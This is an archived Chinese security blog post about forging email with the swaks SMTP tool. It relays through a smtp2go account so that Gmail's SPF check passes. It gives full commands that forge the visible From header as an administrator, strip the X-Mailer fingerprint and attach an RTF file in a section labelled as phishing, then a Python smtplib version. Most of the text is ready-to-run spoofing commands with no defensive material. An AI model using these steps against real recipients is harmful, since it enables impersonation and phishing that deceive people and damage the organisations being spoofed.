---
title: Swaks伪造邮件
author: Rvn0xsy
blog_name: 倾旋的博客
blog_url: https://payloads.online/
source_url: https://payloads.online/archivers/2019-05-09/1
published_at: '2019-05-09'
archived_at: '2026-12-29'
category: 13-network-system
tags:
- 高效
summary: 0x00 swaks swaks - Swiss Army Knife SMTP, the all-purpose smtp transaction tester. swaks堪称SMTP协议的瑞士军刀，使用它我们可以灵活的操作SMTP协议报文，这篇文章主要是记录一下我是如何伪造一封邮件绕过gmail的检测。
  通常最简...
license: 版权归原作者所有
content_hash: sha256:58e0aa803ad4ee7c4c9a11a3ce1731afba09e76f4dd289dd710bdbe9555060ea
---

> **原文标题**：Swaks伪造邮件
> **作者 / 博客**：Rvn0xsy（[倾旋的博客](https://payloads.online/)）
> **原文链接**：<https://payloads.online/archivers/2019-05-09/1>
> **发布日期**：2019-05-09 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

2019.05.09·
倾旋

本文目录

- - [0x00 swaks](#0x00-swaks)
  - [0x01 smtp2go](#0x01-smtp2go)
  - [0x02 swaks发送邮件](#0x02-swaks发送邮件)
  - [0x03 SPF验证原理](#0x03-spf验证原理)
  - [0x04 绕过SPF](#0x04-绕过spf)
  - [0x05 Header](#0x05-header)
  - [0x06 附件、钓鱼](#0x06-附件钓鱼)
  - [0x07 Python也可以做](#0x07-python也可以做)

## 0x00 swaks

swaks - Swiss Army Knife SMTP, the all-purpose smtp transaction tester.

swaks堪称SMTP协议的瑞士军刀，使用它我们可以灵活的操作SMTP协议报文，这篇文章主要是记录一下我是如何伪造一封邮件绕过gmail的检测。

通常最简单的发送命令：

```bash
swaks --to [email protected] --server test-server.example.net
```

但是邮件头中会带上`X-Mailer`：

[![2019-05-09-14-24-53](./images/01.webp)](https://images.payloads.online/74cbdcfa-4f5f-11ec-9bc1-00d861bf4abb.png)

同时，SPF检测会FAIL。

## 0x01 smtp2go

这个是从evi1cg师傅那里看到的，smtp2go主要是相当于邮件托管，可以分发子账户进行发送。

地址：https://support.smtp2go.com/hc/en-gb

（邮箱注册）普通账户可以免费发1000封邮件。

分配好账户后，可以通过swaks进行登录发送邮件：

[![2019-05-09-14-28-50](./images/02.webp)](https://images.payloads.online/750c7a8a-4f5f-11ec-889d-00d861bf4abb.png)

## 0x02 swaks发送邮件

```bash
swaks --to [email protected] --from [email protected] --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASS>
```

但是上面这个邮件无法绕过SPF。

## 0x03 SPF验证原理

如果mail.smtp2go.com是我的邮件服务器，那么gmail服务器收到的源IP也肯定是mail.smtp2go.com的IP。

gmail会校验邮件发送者的IP是否存在于smtp.from的域名spf配置列表里。

而上面这条命令：

```bash
swaks --to [email protected] --from [email protected] --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASS>
```

smtp.from就是[[email protected]](/cdn-cgi/l/email-protection)，和mail.smtp2go.com的IP肯定不同，所以SPF校验失败，而校验失败的邮件，会有很高的几率被扔到垃圾邮件中。

默认情况下，如果未设置Mail.From也就是邮件头的From，则会使用smtp.from作为Mail.From。

[![2019-05-09-14-38-39](./images/03.webp)](https://images.payloads.online/7546e2d8-4f5f-11ec-8699-00d861bf4abb.png)

## 0x04 绕过SPF

由于邮件显示的是Header中的From不是smtp.from，因此可以将smtp.from设置为正常的邮件服务器地址，伪造一个Mail.From即可。

```bash
swaks --to [email protected] --from [email protected] --h-From: '管理员<[email protected]>' --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASSS>
```

Gmail接收到这封邮件后，会校验`--from [email protected]`中的smtp2go.com是否等于mail.smtp2go.com的IP，由于是相等的，所以完成了SPF的校验。

而DKIM是校验邮件完整性的，smtp2go与Gmail直接使用的是TLS，不会发生什么问题。

[![2019-05-09-14-42-55](./images/04.webp)](https://images.payloads.online/758edade-4f5f-11ec-947a-00d861bf4abb.png)

## 0x05 Header

swaks支持自定义某些Header，参数如下：

```bash
swaks --header-<Name> <Value>
```

如果我想去除Mailer特征，就可以这么做：

```bash
swaks --header-X-Mailer gmail.com --to [email protected] --from [email protected] --h-From: '管理员<[email protected]>' --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASSS>
```

## 0x06 附件、钓鱼

```bash
swaks --header-X-Mailer gmail.com --to [email protected] --from [email protected] --h-From: '管理员<[email protected]>' --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASSS> --attach /tmp/sss.rtf
```

定制发送：

```bash
swaks --data /tmp/mail.data --header-X-Mailer gmail.com --to [email protected] --from [email protected] --h-From: '管理员<[email protected]>' --ehlo gmail.com --body hello --server mail.smtp2go.com -p 2525 -au <USER> -ap <PASSS> --attach /tmp/sss.rtf
```

/tmp/mail.data中是原始的邮件报文。

## 0x07 Python也可以做

```python
#!/usr/bin/python
# -*- coding: UTF-8 -*-

import smtplib
from email.mime.text import MIMEText
from email.header import Header

mail_host="mail.smtp2go.com"
mail_user=""
mail_pass=""

sender = '[email protected]'
receivers = ['[email protected]']

message = MIMEText('Hello World', 'plain', 'utf-8')
message['From'] = Header("[email protected]", 'utf-8')
message['To'] =  Header(receivers[0], 'utf-8')

subject = 'SMTP 邮件测试'
message['Subject'] = Header(subject, 'utf-8')

try:
    smtpObj = smtplib.SMTP()
    smtpObj.connect(mail_host, 25)
    smtpObj.login(mail_user,mail_pass)
    smtpObj.sendmail(sender, receivers, message.as_string())
    print "Success"
except smtplib.SMTPException:
    print "Error"
```

[←DllMain与rundll32详解](https://payloads.online/archivers/2019-10-02/1/)[Nmap扩展开发（一）→](https://payloads.online/archivers/2019-04-24/1/)
